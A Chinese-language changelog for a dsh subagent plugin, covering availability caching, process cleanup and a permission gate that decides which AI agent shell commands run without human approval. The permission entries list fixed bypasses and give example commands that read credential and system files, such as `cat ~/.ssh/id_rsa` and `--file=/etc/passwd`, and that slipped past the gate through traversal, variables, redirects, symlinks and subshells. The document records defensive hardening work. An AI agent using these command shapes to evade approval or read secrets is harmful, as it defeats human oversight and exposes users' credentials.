## [0.7.33] — 2026-12-31

**可用性探测瞬态失败不再写 24h 负缓存（Track C1）。**

- `lib/availability.js`：区分瞬态失败（`--version` 超时、被信号杀掉、临时资源不足类
  spawn 错误 EMFILE/ENFILE/ENOMEM/EAGAIN/EINTR/EBUSY/ETIMEDOUT）与确定性失败
  （ENOENT/非零退出码等）。瞬态失败不写 24h 负缓存、不改动既有状态（未知保持乐观
  可用），仅在内存记录 `retryAt` 并按 60s → 5min 短退避重试（最多 2 次，间隔与
  定时器可注入以便测试）；取消/abort 不写缓存不重试，`cancel()`/`dispose()` 清除
  重试定时器；成功写正缓存，确定性失败仍写负缓存并触发 `onUpdate`。`retryAt(name)`
  暴露待重试时间戳。默认 `--version` 探测超时提升为 10000ms
  （`DEFAULT_AVAILABILITY_PROBE_TIMEOUT_MS`）。
- `lib/config.js` + `lib/index.js`：新增 `availabilityProbeTimeoutMs`（默认 10000ms，
  正整数校验），创建可用性监视器时传入 `timeoutMs`；`providerProbeTimeoutMs`
  语义不变（仍只用于 provider catalog 探测）。
- 测试：`test/availability.test.js` 更新超时语义并新增超时保持乐观可用/登记重试、
  重试成功更新正缓存、瞬态失败最多重试 2 次后停止、信号杀掉属瞬态、ENOENT 仍写
  负缓存且不重试、cancel/dispose 清除重试定时器不写缓存、默认超时常量；
  `test/config.test.js` 覆盖 `availabilityProbeTimeoutMs` 合法/非法值。
- 文档：README/README.zh 配置说明补充瞬态失败语义与 `availabilityProbeTimeoutMs`，
  仍可删除 `$DSH_HOME/data/dsh-plugin-product-subagents/availability.json` 清理缓存。

## [0.7.32] — 2026-12-30

**启动与收尾优化（T-B）：可用性缓存、懒目录探测、ACP 优雅收尾与生命周期收口。**

- `lib/availability.js`：apply 路径不再同步 `spawnSyncProduct('--version')`（实测阻塞
  ~1.9s）。同步阶段只做 PATH/可执行检查 + 持久化缓存
  `$DSH_HOME/data/dsh-plugin-product-subagents/availability.json`（version=1、原子写、
  临时文件名带 pid+随机后缀、0600，键含 product+解析路径+mtime/size，TTL 默认 24h
  可配 `availabilityCacheTtlMs`）；缓存命中零进程。未命中/过期且 PATH 存在时先乐观
  可用，再由 `createAvailabilityMonitor` 串行异步 `--version`（4s 超时、无 shell、
  超时/取消 SIGKILL、按 provider single-flight），失败更新
  `registered/command/reason`、写入负缓存并发 `product-subagents/availability-updated`；
  PATH 不存在同步不可用。负缓存恢复：CLI 替换/升级（mtime/size 变化）、TTL 过期或
  删除 `availability.json`。`detectAvailability` 保留同步导出但不再 spawnSync。
  `resolveCommand` 去 PATH 引号、按 PATHEXT 展开并归一化为绝对路径。
- `lib/index.js` 生命周期收口：可用性监视器新增 `cancel()`/`dispose()`（取消标记、
  清定时器、SIGKILL 活跃探测进程、阻断串行循环、取消后不写缓存/不改状态/不发事件）；
  provider 探测新增 `cancel()`/`dispose()`（中止在途等待、阻断后续目标、不落盘/
  不发事件、探测结束确保终止已 spawn 进程）；插件 teardown 清理 dispose/startup
  定时器并调用两者 cancel。可用性验证失败后，宿主直接调用 provider `start()` /
  `prepareContinuable()` 或直接创建 continuable 子代理（`agent/created`）都会以
  明确错误拒绝（与 `product_delegate` 口径一致），不再拉起已知不可用 CLI。
- `lib/provider-catalog.js` + `lib/index.js`：provider 目录启动懒化——热/过期缓存启动
  不自动探测外部 CLI；仅空目录（首次安装）在 ready 后延迟 1.5–3s（含 jitter）后台
  串行探一次。`providerProbeOnStart: true` 显式启用过期项后台刷新，`false` 完全关闭，
  未配置用懒策略；保留持久化目录/TTL/inFlight 去重/串行与显式刷新入口
  `product-subagents/probe-provider`（不受开关/TTL 限制）。**时序修正**：目录探测
  （启动或显式请求）先等待可用性异步验证落定，并在触发时重新过滤
  `availability[name].registered === false` 的项，避免冷启动同时拉起 `--version`
  与 ACP 探测会话。`providerProbeTimeoutMs` 仍来自 profile 配置。注：`mcpServers: []`
  只控制 DSH 传给 ACP 会话的 MCP 清单，不会关闭 CLI 自身加载的 MCP；不添加猜测性
  `--no-mcp`/环境变量抑制。
- `lib/bridges/acp.js`：`dispose` 的 `session/close` 改为有界等待（≤250ms，且不超过
  grace），永不 resolve / 同步抛错 / 异步 reject / 迟到 rejection 都不阻塞收尾并继续
  `terminateGracefully`；仅在 agent 声明 `sessionCapabilities.close` 时调用
  `closeSession`（能力未知的旧 remote 仍按有界尝试处理）。随后先 `stdin.end()` +
  有界等待（默认 1s；`disposeGraceMs` 是桥接层构造入参，限制 500–1500ms，**不是**
  插件 config 项）再 `SIGTERM`，仍未退出则 `SIGKILL` 兜底；无 stdin、无事件接口的
  句柄也有边界处理。中断/重连路径的 fire-and-forget `closeSession` 吞掉异步 reject。
  Windows 通过 `lib/run.js` 的 `killProcessTree` 使用 `taskkill /PID /T /F` 杀进程树
  （`availability` / ACP 收尾 / `runCommand` 统一复用）。
- `lib/config.js`：新增 `availabilityCacheTtlMs`。
- 测试：新增 `test/availability.test.js`（同步 PATH/缓存、异步成功/失败/超时/
  single-flight、负缓存、mtime/size 与 TTL 失效、600 权限、cancel 阻断/杀进程/不写
  缓存/不发事件、缓存损坏与写入失败、PATH 引号与 PATHEXT 静态模拟）、
  `test/provider-catalog-lazy.test.js`（热/过期/空目录启动策略、开关语义、显式刷新
  与并发去重、prober cancel 与进程终止）、`test/acp-dispose.test.js`（stdin 优雅退出、
  有界转 SIGTERM、SIGKILL 兜底、已退出不重复发信号、closeSession 永不 resolve/迟到
  rejection/同步抛错、无 stdin、能力声明与无事件接口边界）、
  `test/apply-lifecycle.test.js`（apply 不调用 spawnSync、验证失败后 start/
  prepareContinuable 明确拒绝、teardown 取消挂起探测与启动定时器、可用性验证先于
  catalog 探测的时序与失败项过滤）；`test/run.test.js` 覆盖 Windows taskkill 模拟，
  `test/config.test.js` 覆盖新配置项。全部 fake spawn/bridge，不依赖真实 CLI/API Key。
- 验证：`npm test` 全部通过；`npm run lint` 通过；`npm run check:host` 0 FAIL（仅既有
  legacy `prepareContinuable` warning，host contract OK on @deepseek-ai/dsh@0.4.0-rc.2）。

## [0.7.31] — 2026-12-27

**兼容性跟进：dsh `0.4.0-rc.1` 适配。**

- `engines.dsh` 与 peer 依赖 `@deepseek-ai/dsh-subagent` / `@deepseek-ai/dsh-tools`
  上界放宽为 `<0.5.0-0`（下界 `>=0.2.3-alpha.3` 保留）；`@deepseek-ai/cordis` peer
  保持 `^4.2.0-alpha.2`（4.3.0 已满足）。
- 0.4.0-rc.1 的 `SubagentCapabilities` 移除了 `outputSchema`（只剩
  `agentOptions` / `agentPreset` / `depthLimit`），`assertCapabilities` 忽略该字段，
  `SubagentStartRequest.outputSchema` / `SubagentResult.structured` /
  `STRUCTURED_OUTPUT_TOOL` 均不存在：
  - `scripts/check-host-compat.mjs`：`LEGACY_CAPABILITY_KEYS` 加入 `outputSchema`；
    第 5 步 honest-false 探针仅在宿主契约仍包含 `outputSchema` 时探测，0.4 下跳过并
    输出 ok 说明。
  - `lib/host-compat.js`：`PROVIDER_CAPABILITIES` 保留 `outputSchema: false`（旧
    0.2/0.3 宿主仍需要其 loud 拒绝；0.4 忽略多余键），相关注释同步说明 0.4 起不再协商。
  - `test/capabilities-contract.test.js`：契约键改为 3 键
    （`agentOptions` / `agentPreset` / `depthLimit`），`outputSchema` 归入 legacy；
    保留旧契约下 `outputSchema: false` 的 loud 拒绝测试。
- 验证：`npm test` / `npm run lint` 通过；`DSH_RUNTIME_ROOT=<0.4.0-rc.1> npm run
  check:host` 0 FAIL（唯一 warning 为 0.3.x 起宿主不再调用的 legacy
  `prepareContinuable` 钩子）。

### dsh 0.3.0 适配

**功能性改造：dsh `0.3.0-rc.1` 移除了 `SubagentProvider.prepareContinuable()`。**

- 0.3.x 的 continuable 缝隙改为「声明 + 宿主自建 child」：provider 声明
  `continuable: true`，`startActivation` 直接走 `manager.startLocal`，全程不再
  回调 provider（`@deepseek-ai/dsh-subagent` lib/index.js:3381-3390）。原来
  `prepareContinuable` 里做的「建 bridge → 写 binding → persistRemote →
  emitBoundConfigOptions」整体搬到串行的 `agent/created` 监听器：宿主先写好
  `subagent/descriptor` 再派发该事件，事件在首条 prompt 入队前完成，监听器抛错
  会让 `agents.create()` 回滚（所以建 bridge 失败是可见错误，不是静默 child）。
- 新增 `lib/continuable-binding.js`（`bindContinuableChild` /
  `bridgeNotReadyError` / `PRODUCT_BRIDGE_NOT_READY`）与
  `lib/host-compat.js` 的 `readSubagentDescriptor()`（在插件侧折叠
  `subagent/descriptor`，0.2.x 主机不导出 `parseSubagentDescriptor`）。
- 首轮投递前 bridge 未就绪时**不再静默**：`product_delegate` 在
  `startActivation` 返回后校验 binding，缺失则 dispose 该 child 并抛
  `PRODUCT_BRIDGE_NOT_READY`；`product_submit` 遇到同类情形也改报该码，替代原来
  的“recovery failed”。
- 兼容：`continuable: true` 与 `prepareContinuable` 并存——0.2.x 主机按方法存在
  选路并提前绑定，0.3.x 主机只认 `continuable` 声明，监听器用 `bindings.has()`
  跳过已绑定 child，两条路径不会重复绑定。`engines.dsh` 与 peer
  `dsh-subagent` / `dsh-tools` 放宽为 `>=0.2.3-alpha.3 <0.4.0-0`，cordis peer
  保持 `^4.2.0-alpha.2`。
- `scripts/check-host-compat.mjs` 新增三项断言（`continuable: true` 已声明 /
  `agent/created` 绑定链路存在 / 按**已安装宿主**的实际选路决定
  `prepareContinuable` 该留还是该删）；`npm test` 新增
  `test/continuable-binding.test.js`（创建期绑定、失败不留半绑定、孤儿 child
  报错并 dispose、descriptor 识别）。

### 权限：逐路径并集（v0.7.30 语义）与终审 fail-closed 修订

- **并集语义**（`lib/permission-rules.js` 的 `evaluateRuleSources`）：不再要求
  「单条规则覆盖全部请求路径」；每条请求路径被任一规则覆盖即从待授权集合中扣除，
  剩余为空才放行，`uncovered` 只保留真正未覆盖的路径（面板只展示这部分）。
  `B6` 的 `cd sub && cat ../x.txt` 因此由 ask 放宽为 allow（落回工作区）；真正
  越界的 `../../x.txt` 仍转人工。
- **`cwd-escape` 改为"落点已知"**（`lib/permission-rules.js`）：`planSegmentCwds`
  已按磁盘事实折算 `cd` 目标，后续相对路径的基准是确定目录，故 `cd` 逃逸不再让工作区
  档整档失效。工作区档可以继续贡献它确证的**区内**路径，`cd` 目录作为 offender 参与
  "越界落点是否已在 `req.paths`"的核对——核对不过仍整条 fail-closed。修复
  `cd <已记住的外部目录> && cat <工作区内文件>` 这类混合请求被无谓弹窗。
- **终审 Blocker 返修（fail-open 收口）**：
  - **软链 cwd**（`lib/command-segments.js` / `lib/bridges/acp.js` /
    `lib/permission-rules.js`）：`planSegmentCwds` 额外给出生效目录的**物理真身**
    （`physCwd` / `basePhysCwd`），含 `..` 的相对 token 按真身解析（POSIX `..` 在
    软链之后取父级）。`cd WS/link-out && cat ../x.txt`（link-out→OUT）不再把链外
    落点 `OUT/../x.txt` 算成工作区内 `WS/x.txt`；即使 OUT 已被会话规则记住，真实
    读取的链外父级文件仍必须单独授权 ⇒ ask。
  - **cd 段自身重定向**（同上 + `lib/permission-rules.js`）：`cd X > ../y` 的重定向
    在 cd 执行前按**旧目录**解析；提取层与闸门对 cd 段统一用 `baseCwd`，且 cd 逃逸
    后**不再整段跳过** token 扫描。越界写目标因此进入 `req.paths`/offenders 核对，
    不能被对其他路径的授权"顺带"洗白 ⇒ ask。
  - 新增反例测试：F4 + OUT 已授权、`cd <auth> > ../x && cat <ws>/…`、`cd ./link-out`。
- **`askReason` 归因保持既有语义**：撤销上一轮"未覆盖路径全在区内改用 `tier-miss`"
  的改动——该分支在真实调用链不可达（`shapeGate` 优先返回 / 工作区档覆盖全部区内
  路径），只被合成 verdict 测到。恢复 `covered > 0 ⇒ paths-partial`，不留不可达分支。
- **返修（终审阻塞 fail-open）**：形状/分段闸门失败的工作区规则**不再贡献覆盖**，
  除非闸门判出的越界落点已全部出现在请求路径里（可被会话/落盘档判定）；修复
  `cp --target-directory=../outside`、`cat notes.txt ../*.txt`、`cat --file=/etc/passwd`、
  `cd <软链> && cat ../x.txt` 被自动放行的回归。保留真实 `shapeGate` 归因。
- **`cd` 折算校验**（`parseCdSegment` / `resolveCdDir` / `planSegmentCwds`，
  `lib/command-segments.js`）：目标必须存在、是目录、**可进入**（X_OK 逐级检查）、
  且没有多余操作数，否则不折算（`cd missing; …`、`cd sub extra; …`、
  `chmod 000 dir; cd dir` fail-closed）。无 session cwd 时绝对 `cd` 仍可折算。
- **子 shell 语义**：`|` 两侧与 **以 `&` 结尾的整条 AND-OR 列表**（`a && b &`）
  里的 `cd` **不得延续**到后续段（`cd sub | cat ../x.txt`、`cd sub && echo a & cat
  ../x` 由 allow 修正为 ask）；`;` / `&&` / `||` / 换行组成的非后台列表仍延续。
  提取层、形状闸门、`executeScopeOf` 共用 `planSegmentCwds` 单点口径。
- **选项取值即路径**：闸门与提取层共用 `tokenPathValue`——`--file=/etc/passwd`、
  `--target-directory=../outside`、粘连短选项 `-t../outside` / `-o../a.out` /
  `-cf../out.tar` 都按取值解析：长选项取**第一个** `=`（`--file=/etc/a=b` 保留
  `/etc/a=b`），短选项优先粘连路径（`-o../a=b` 保留 `../a=b`），普通路径里的 `=`
  不剥离（`/etc/a=b.txt` 仍是完整路径）。修复整条 token 被 resolve 成
  `<ws>/-t../…` 假区内路径导致的绕过（v0.7.28 起既有漏洞）。
- **续行归一**（`lib/command-segments.js` 的 `normalizeSegments`）：`&&` / `||` / `|`
  后的换行是 shell 续行，不结束 AND-OR 列表、不破坏管道语义
  （`cd sub &&⏎true & cat ../x`、`true |⏎cd sub && cat ../x` 由 allow 修正为 ask）；
  `&` 后换行仍保留后台列表边界（`cd sub &⏎cat ../x`）。
- **`|&` 与 `&>`**：`|&` 按管道处理（不是 `|` + 后台 `&`）；`&>` / `&>>` 作为
  重定向留在段内，不再误切成后台列表（`cd sub &> /dev/null && cat ../x` 恢复 allow）。
- **粘连短选项的裸 `..`**：`-t..`、`-C..`、`make -C..` 的取值按路径判定（此前
  `tokenPathValue` 只认 `../`/`./`/分隔符，整条 `-C..` 被跳过 ⇒ 越界漏判）。
- **转义/正则文本**：POSIX 下 `grep "foo\|bar"`、`sed 's/a\|b/x/p'` 不再被当成
  "判不出路径"而误弹；仅 `..\x` / `.\x` / UNC 形态保留 fail-closed。
- **残片收窄（第 5 轮终审）**：`isBackslashFragment` 只把**裸词**尾 `\`
  （`NoteFromClearErr\`）当转义残片；含 `/`、`~`、`..` 的尾 `\` token 是真实路径
  客体，先经 `stripTrailingBackslashEscape` 剥成原路径再判定。
  `cat /etc/passwd\`、`cat ~/.ssh/id_rsa\`、`head -1 ../x/Makefile\`、
  `ls /Library/Application\ Support/` 不再被整条丢弃（paths:[]）而自动放行。
- **逻辑行归一（第 5 轮终审）**：切段前先删词首 `#` 注释到行尾、拼接未转义
  `\`+换行（单引号内除外）。`cd sub && # c` ⏎ `true & cat ../x` 与
  `cd sub && \` ⏎ `true & cat ../x` 的 `&` 后台列表不再逃逸（ask）。
- **分组深度（第 5 轮终审）**：`planSegmentCwds` 维护 `(` / `{` 深度，组内与
  花括号组管道左的 `cd` 不写回主 shell，组结束（`}` / `)` 关闭）恢复主目录：
  `(\ncd sub\n); cat ../x`、`{\ncd sub\n} | cat ../x`、
  `cd sub && (\ntrue\n) & cat ../x` 由 allow 修正为 ask；`listEndsWithAmp` 也不再
  把组内换行当列表结束。
- **裸 `.` / `..`**：`ls ..`、`grep -rn x ..` 现在会提取并按父目录判定（HEAD 漏判、
  曾可自动放行）；`. ` 落在工作区内照常放行，`..` 越界转人工。
- **Windows 路径**：`PATH_TOKEN_RE` / `SEGMENT_TOKEN_RE` 不再把 `C:\…` 按 `:` 切碎；
  `hasPathSeparator` 与 `isBackslashFragment` 均平台感知（win32 的 `dir\` 是相对
  目录，POSIX 下才按转义残片丢弃）。修复 `cat C:\Users\x` / `cat ..\outside\f`。
- **授权范围**：`permission-pending.paths`（面板展示）与 legacy（客户端未回传
  `paths`）的 `allow-session` / `allow-always` 都只使用 `uncovered`/已展示路径，
  不再写入被规则覆盖的区内路径；`allow-always` 的 `expand` 仍沿用既有"文件取父目录"规则。
- 新增回归：`test/workspace-command-scope.test.js` 的 F1–F37（含 `|`/`&`、`chmod 000`、
  粘连短选项、叠加工作区宽规则、disk allowlist 原始现场、尾 `\` 路径形态、
  注释/反斜杠续行、多行子 shell/花括号组）、
  `test/permission-handler-wiring.test.js` 的「legacy 部分覆盖」。
- **已知取舍**：`mkdir -p newdir && cd newdir && …`、`git clone … && cd <新目录> && …`
  仍会弹窗——cd 目标在命令开始时不存在，静态无法确认命令内是否成功创建；
  保守 fail-closed（宁可多问一次，F32 已钉住该行为）。
- **测试并发**：`npm test` 默认并发下既有 G3 性能阈值（`test/dangerous-commands.test.js`
  的 400ms）偶发抖动；与本次权限改动无关，`--test-concurrency=4` 稳定通过。

## [0.7.30] — 2026-11-29

**兼容性跟进：dsh `0.2.3-alpha.3` / cordis `4.2.0-alpha.2`。**

- `engines.dsh` 改为 `^0.2.3-alpha.3`;peer 依赖
  `@deepseek-ai/dsh-subagent` / `@deepseek-ai/dsh-tools` 对齐 `^0.2.3-alpha.3`,
  `@deepseek-ai/cordis` 对齐 `^4.2.0-alpha.2`,重新生成 `package-lock.json`。
- 代码无需改动:`npm run check:host` 在真实 `0.2.3-alpha.3` 安装上全项通过
  (`defineTool` 的 `output { schema, render }` 契约、`ToolRuntime.register` 形状、
  `SubagentCapabilities` 成员集合 `agentOptions/agentPreset/outputSchema/depthLimit`、
  `snapshotEvents()` 日志读取口、`ctx.get('approval')` 的
  `request`/`effectivePolicy`/`setPolicy`、6 个工具的运行时注册、`jsonSafe()`
  结果契约均未变);`npm test` / `npm run lint` 全绿。仅更新 README(中/英)与
  CHANGELOG 的支持版本说明。

## [0.7.29] — 2026-11-24

**兼容性跟进：dsh `0.2.3-alpha.2` / cordis `4.2.0-alpha.1`。**

- `engines.dsh` 改为 `^0.2.3-alpha.2`;peer 依赖
  `@deepseek-ai/dsh-subagent` / `@deepseek-ai/dsh-tools` 对齐 `^0.2.3-alpha.2`,
  `@deepseek-ai/cordis` 对齐 `^4.2.0-alpha.1`,重新生成 `package-lock.json`。
- `engines.node` 改为 `^24.22.3 || >=26.13.1`(dsh 0.2.3-alpha.1 起的运行时下限,
  Node 22 不再支持);CI 矩阵同步为 Node 24/26。
- 代码无需改动:`npm run check:host` 在真实 `0.2.3-alpha.2` 安装上全项通过
  (`SubagentCapabilities` 成员、`listDescendants` 目录面、`snapshotEvents()`
  日志读取口、6 个工具的运行时 `defineTool` 形状、`jsonSafe()` 结果契约);
  `npm test` / `npm run lint` 全绿。仅更新 README(中/英)与 CHANGELOG 的
  支持版本说明。

## [0.7.28] — 2026-10-31

**分段静态判定：工作区内的日常命令不再弹窗；面板显示命令原文 + 拦截原因。**

### 一、分段判定（本仓 `lib/permission-rules.js`）

现场（真机矩阵，标准 senior-dev / codebuddy `permission: interactive`，以"界面上实际
弹不弹"为准）：下面这些**日常命令**在工作区内仍误弹 ——

| 命令 | 0.7.27 | 0.7.28 |
|---|---|---|
| `ls` / `git status --short` / `cat package.json` | ALLOW | ALLOW |
| `node -e "console.log('ok')"` | **ASK（误弹）** | ASK（**刻意保留**） |
| `grep -rn "x" lib \| head -3` | **ASK（误弹）** | ALLOW |
| `echo hi > a.txt && cat a.txt` | **ASK（误弹）** | ALLOW |
| `mkdir -p subdir` / `touch a.txt` | ASK/ALLOW 不一 | ALLOW |
| `ls test/*.test.js` / `cd test && ls` / `cat 一句话/x.txt` | ASK | ALLOW |

根因两层：① 路径提取只认绝对路径 ⇒ 相对/无路径命令 `paths=[]` ⇒ 工作区档无判据；
② 形状闸门（`unsafeShapeOf`）把 `multi-command` / `pipe-to-interpreter` 一刀切转人工。

修法：新增纯函数 **`segmentScopeOf(commandText, cwd)`**（`lib/permission-rules.js` 导出）：

1. 按 `&&` `||` `;` `|` 换行**切段**（`lib/command-segments.js`，保留分隔符；
   引号内不切、换行一律切且重置引号，与 `dangerous-commands.js` 的 `splitSubCommands` 同口径）；
2. 逐段把路径 token 用**该段的生效目录**（含前面的 `cd` 链，`planSegmentCwds` / `resolveCdDir` 与
   `executeScopeOf` 共用同一实现）做 `path.resolve` 归一化，再判是否落在工作区子树内
   （`resolveRealPath`，软链按真身判，与路径档同源）；
3. **所有段的全部路径 token 都在工作区内** ⇒ 工作区档放行（`via: 'segment'`）；
   已提取路径仍要求**全覆盖**（双保险）。

**仍必须转人工**（逐条有单测）：`$(…)` / 反引号 / `${VAR}` / `$VAR`、`~/…`、`../`、
解析后越界、管道右侧解释器、危险命令（门在最前，不动）、**内联代码执行**
（`node -e` / `python -c` / `perl -e` / `ruby -e` / `sh -c` —— 静态判不出落点，
刻意保留，注释已写明理由）、通配符 token（唯一例外：非通配前缀目录在工作区内且不含 `..`，
如 `<WS>/test/*.test.js`）。

判定顺序**未动**：危险门 → 形状/分段闸门 → workspace 档 → 原四档；`coversCwd` 之外的
规则（会话档 / 落盘档 / provider 白名单）一条都没放宽。

### 二、面板显示命令 / 原因（配合主仓 1.12.25）

`product-subagents/permission-pending` 载荷新增两个**纯加法**字段：

- `commandText`：执行类帧的命令正文原文；
- `askReason`：从"只有危险门带"扩成**所有 ASK 都带**，枚举 `danger` / `shape:<id>` /
  `no-command-text` / `no-paths` / `paths-partial` / `no-workspace-cover`。

`danger*` 四件套（dangerRule / dangerSegment / dangerCommand / dangerCommandOmitted）
仍**只在危险门命中**时出现。老消费方按未知字段忽略，形状兼容；对应的旧用例
（`permission-handler-wiring.test.js` 的"非危险 ASK 不带归因"）已按新契约更新。

### 一·补（追加 B/C）：相对越界操作数**进 paths**，手动登记的目录能覆盖它

现场：用户在面板里把 `../../package.json` 改成目录 `…/develop` 并「记住会话内允许」，
之后同样的命令**照旧弹**。根因不在规则层，而在**提取层把越界操作数整条丢了**：

| 位置 | 旧行为 |
|---|---|
| `lib/bridges/acp.js:318` | `if (!isWriteTarget && !existsSync(resolved)) continue` —— 落点不存在 ⇒ 丢 |
| `lib/bridges/acp.js:324` | `classifyPathToken(...) !== 'path'` —— 只收 `path`（`../x` 其实是 `path`，真正丢它的是上一行） |

修法（`lib/bridges/acp.js`）：

- 新增 `isStructuralRelative(raw)`（含分隔符 / 就是 `.`/`..`）⇒ **豁免存在性校验**。
  理由：`path.resolve` 对结构化相对路径是**确定性**的，不依赖运行时也不依赖磁盘；
  进 `paths` 只影响"规则能否匹配到这条客体"，自动放行仍要过形状闸门。
- 收窄边界（旧行为逐字保留）：**裸文件名**（`missing.txt`，无分隔符）仍要求存在
  —— 那是散文误判高发形态；`$HOME/x` / `${VAR}/x` / `*.js` / `a[0]` 仍是 `uncertain`
  并丢弃（v0.7.25 B1 的教训：resolve 成 `<cwd>/字面量` 会落进工作区子树 ⇒ fail-open）。

同时放宽闸门口径（`lib/permission-rules.js`）：

- `relative-traversal` **不再是文本级闸门**：`..` 的归一化是确定性的，改成在
  `segmentTokenBlock` 里逐 token 归一化后判归属 —— 落在区内 ⇒ 不拦（该 token 已在
  `paths` 里，由路径档/会话档正常判定）；落在区外 ⇒ `relative-traversal`。
  仍转人工的只有"算不准"的：变量展开 / 通配符 / 归一化失败 / `cd` 链（`extractPaths`
  的基准是启动 cwd，与段生效目录不同 ⇒ 覆盖判定自然不通过）。
- `variable-expansion` 文本级闸门**原样保留**（`${HOME}/x` 之类字面量不是真身）。
- 选项形态（`--file=../x`）取 `=` 之后的路径部分再归一化（否则整条会被当成
  `<cwd>/--file=../x` 落在区内 ⇒ 越界被吞）。
- 显式授予的会话/落盘规则**本来就先于**工作区档评估（`evaluateRuleSources` 的顺序），
  形状闸门只收紧 `coversCwd` 的工作区默认规则 —— 本轮不动这个顺序，只补用例钉住。

### 测试

- `test/workspace-command-scope.test.js`：新增 S1（10 条必须 ALLOW）/ S2（11 条必须 ASK）/
  S3（危险门归因最前）/ S4（`shape:inline-code` + commandText）+ `segmentScopeOf` 判定表
  17 条（纯函数）。文件内 40 条全绿。
- 全量 `node --test`：780 条全绿；`node scripts/lint.js`：64 文件通过。

## [0.7.27] — 2026-10-31

**形状闸门补 `<` / `>`：重定向操作数搭车放行（fail-open）。**

v0.7.26 两条形状规则的前置字符类是 `(^|[\s=:'"(\[{])`，即 `../` / `$VAR` 前面
**必须**是“分隔符”。但重定向操作数前面是 `<` / `>`，中间没有空白：

| 命令 | 修前 | 修后 |
|---|---|---|
| `cat <WS>/x.txt<../../.ssh/id_rsa` | **ALLOW（workspace/paths）** | ASK |
| `cat <WS>/x.txt>../../.ssh/id_rsa` | ASK（`>` 侧本就提取到越界路径，偶然安全） | ASK |

改法：前置字符类扩为 `(^|[\s=:'"(\[{<>])`，与主仓 `dsh-agent-dispatch` 1.12.24
的 `lib/host-approval.js` 同步（双向注释已加）。

回归：`test/workspace-command-scope.test.js` 新增 R10d / R10e（`<` / `>` 必须弹）；
红线 R11（工作区内普通命令、glob、中文目录仍自动放行）保持通过。

## [0.7.26] — 2026-10-31

**终审阻塞修复（B3）：ACP 面上的「形状闸门」缺失 ⇒ 只要提取到一条工作区内路径，
越界操作数就能搭车放行。**

v0.7.25 修的是"提取到**零条**路径"时的 `pathFree` 失效；本轮修的是"提取到**一条**
工作区内路径"时的对称缺口：

| 命令 | 修前 | 修后 |
|---|---|---|
| `cat <WS>/package.json ../../.ssh/id_rsa` | **ALLOW（workspace/paths）** | ASK |
| `cat <WS>/x.txt ${HOME}/.ssh/id_rsa` | **ALLOW（workspace/paths）** | ASK |
| `cat <WS>/x.txt $VAR`（`$FOO/x`、`${FOO}/x` 同） | **ALLOW（workspace/paths）** | ASK |

根因：`PATH_TOKEN_RE` 只认绝对路径与"含分隔符的相对路径"，`../../.ssh/id_rsa` 与
`${HOME}/.ssh/id_rsa` **从未**作为独立条目进入 `paths`；而 `coverage` 只看"已提取的
路径是否都在工作区内" ⇒ 路径集只剩工作区内那一条 ⇒ 全站 covered ⇒ 自动放行。
主仓 `dsh-agent-dispatch/lib/host-approval.js` 早有这两条形状判据，但 ACP 子代理走的是
本仓的 `permissionHandler`，判据一条都没有 ⇒ 该修复在 ACP 面上等于没做。

### 改动

1. `lib/permission-rules.js`：新增 `UNSAFE_SHAPE_RULES` + `unsafeShapeOf(commandText)`，
   两条判据**逐字复用**主仓 `host-approval.js:582` / `:589` 的正则（`relative-traversal`、
   `variable-expansion`），注释里互相标注"改动需双方同步"。方向同主仓
   `unsafeCommandShape`：**不是判危险，而是"不猜"**。
2. `ruleCoversRequest`：闸门放在**两条放行判据之前**，且只对 `coversCwd: true` 的规则
   生效 ⇒ 路径档（`paths.length > 0`）与 `cwd` 旁路（`execCwd`）**一起**被挡，
   命中即 `hit: false` 落到人工审批。会话档/落盘档/provider 白名单逐字不变（用户显式
   授权，不受本闸门约束）。
3. `evaluateRuleSources`：把命中的规则 id 以 `shapeGate` 字段带回，供日志归因（纯加法）。
4. `lib/index.js`：`executeScopeOf` 从"仅 `reqPaths` 为空时算"改为**只要不是危险命令
   且有 `bindCwd` 就算**——它的 `command` 是闸门的唯一输入，此前这个分支拿不到正文 ⇒
   闸门形同不存在。`execCwd` 的取值条件逐字不变（仍要求 `reqPaths.length === 0`）。
5. `test/workspace-command-scope.test.js`：新增 R10a/R10b/R10c（越界与三种变量写法必须弹）
   与 R11（工作区内普通命令仍自动放行，红线）。

### 未改动（明示）

- 未改 `isJunkPathToken` / `classifyPathToken` 三态口径，未动高危名单，未改主仓代码。
- `PATH_TOKEN_RE` 仍只认绝对路径与含分隔符的相对路径：本轮靠形状闸门兜住，
  不扩大 `paths` 口径（那会连带改变写入授权集）。

## [0.7.25] — 2026-10-31

**终审阻塞修复（B1/B2）：元字符路径被当垃圾丢弃 ⇒ `pathFree` 失效 ⇒ 工作区外读写静默放行。**

v0.7.24 的 H2 收口用了**二态**判据（`junk` / 非 junk），而且把同一个判据接到了
`commandMentionsPath`（`executeScopeOf` 的 `pathFree` 守卫）上。结果是**双重失效**：

1. `scanExecuteCommandPaths` 把 `cat $HOME/.ssh/id_rsa`、`cat ~/.ssh/*`、`ls /etc/*.conf`
   这类 token 判成"代码片段"丢掉 ⇒ `paths` 为空；
2. `commandMentionsPath` 用**同一个**判据把**同一个** token 也丢掉 ⇒ `pathFree` 仍判 `true`
   ⇒ `lib/index.js` 给出 `execCwd = 工作区` ⇒ `permission-rules.js` 的 `coversCwd` 旁路命中
   ⇒ **自动放行**。

v0.7.24 注释里那句"不存在的绝对路径本来就读不到也写不了"是**错的**：glob 由 shell 展开，
`/etc/*.conf` 真实可读，`echo x > ~/.*rc` 真实可写。丢掉的不是"读不到的路径"，
而是"字面量 ≠ 真身"的路径。

### 改动

1. `lib/bridges/acp.js`：新增导出 `classifyPathToken(raw, absHint)`，**三态**：
   - `junk`（唯一允许丢弃）：单字符语法残片 `{ } ( ) [ ] | \ `` ` ``、`undefined`/`null`/`NaN`
     路径段、`=` 残片、**正则字面量**（以 `/` 开头 + 含 `^`/`$` + 紧跟 `/^` 或含 `\`/`|`）；
   - `uncertain`：含 shell 展开成分 `* ? [ ] { } $ ( ) ^ | \ `` ` `` ⇒ 字面量不是真身；
     绝对形态**收进 paths**（真身归属交规则层按字面子树判），相对形态**丢弃**且**不得**
     算作"命令没碰路径"；
   - `path`：形态正常的路径。
   `isJunkPathToken` 保留为兼容布尔面（`=== 'junk'`）。
2. 三处接线按三态重写：
   - 绝对分支：只丢 `junk`（`uncertain` 必须收下 —— 这是 B1 的修法）；
   - 相对分支：只收 `path`（把 `$HOME/…` resolve 成 `<cwd>/$HOME/…` 会**制造**一条工作区内的
     假路径，反而自动放行）；
   - `commandMentionsPath`：只把 `junk` 当"不是路径"，`uncertain` **一律**返回 `true`
